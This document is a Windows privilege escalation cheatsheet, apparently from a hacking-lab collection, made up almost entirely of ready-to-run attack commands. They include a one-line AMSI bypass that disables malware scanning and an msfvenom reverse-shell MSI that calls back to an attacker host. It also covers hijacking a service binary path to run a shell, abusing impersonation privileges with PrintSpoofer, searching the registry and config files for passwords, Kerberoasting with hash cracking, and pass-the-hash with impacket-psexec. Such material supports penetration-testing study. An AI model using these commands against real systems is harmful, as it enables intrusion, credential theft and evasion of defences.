# 🪟 Windows Privilege Escalation Cheatsheet
**dockerariy-haxlab**

---

## 1. Initial Enumeration

```cmd
# System info
whoami /all
systeminfo
hostname
net user
net localgroup administrators

# Running processes & services
tasklist /v
sc query
wmic service list brief
```

---

## 2. PowerShell Enumeration

```powershell
# Get patches
Get-HotFix | Sort-Object InstalledOn -Descending

# Installed software
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select DisplayName, DisplayVersion

# Check AMSI bypass (test env only)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

---

## 3. Unquoted Service Paths

```cmd
# Find unquoted paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows" | findstr /i /v """

# If: C:\Program Files\My App\service.exe
# Try: C:\Program.exe or C:\Program Files\My.exe
```

---

## 4. Weak Service Permissions

```cmd
# Check modifiable services
accesschk.exe -uwcqv "Everyone" * /accepteula
accesschk.exe -uwcqv "Users" * /accepteula

# Modify and restart
sc config VulnService binpath= "C:\Temp\shell.exe"
sc stop VulnService
sc start VulnService
```

---

## 5. AlwaysInstallElevated

```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# If both = 1, generate malicious MSI:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f msi -o shell.msi
msiexec /quiet /qn /i shell.msi
```

---

## 6. Token Impersonation

```
# Check privileges
whoami /priv

# SeImpersonatePrivilege → PrintSpoofer / RoguePotato
PrintSpoofer64.exe -i -c cmd

# SeBackupPrivilege → read any file
# SeDebugPrivilege → inject into processes
```

---

## 7. Stored Credentials

```cmd
# Saved creds
cmdkey /list

# Registry passwords
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

# Unattend files
C:\Windows\Panther\Unattend.xml
C:\Windows\sysprep\sysprep.xml

# Config files search
findstr /si password *.xml *.ini *.txt *.config
```

---

## 8. Automated Tools

```powershell
# WinPEAS
.\winPEASany.exe

# PowerUp
. .\PowerUp.ps1; Invoke-AllChecks

# Seatbelt
.\Seatbelt.exe -group=all

# SharpUp
.\SharpUp.exe audit
```

---

## 9. Active Directory (Basic)

```powershell
# Enumerate domain
net user /domain
net group "Domain Admins" /domain

# BloodHound collection
SharpHound.exe -c All

# Kerberoasting
Rubeus.exe kerberoast /outfile:hashes.txt
hashcat -m 13100 hashes.txt wordlist.txt

# Pass-the-Hash
impacket-psexec administrator@IP -hashes :NTLM_HASH
```

---

## Resources

- [GTFOBins Windows (LOLBAS)](https://lolbas-project.github.io)
- [HackTricks Windows PrivEsc](https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation)
- [PayloadsAllTheThings Windows](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
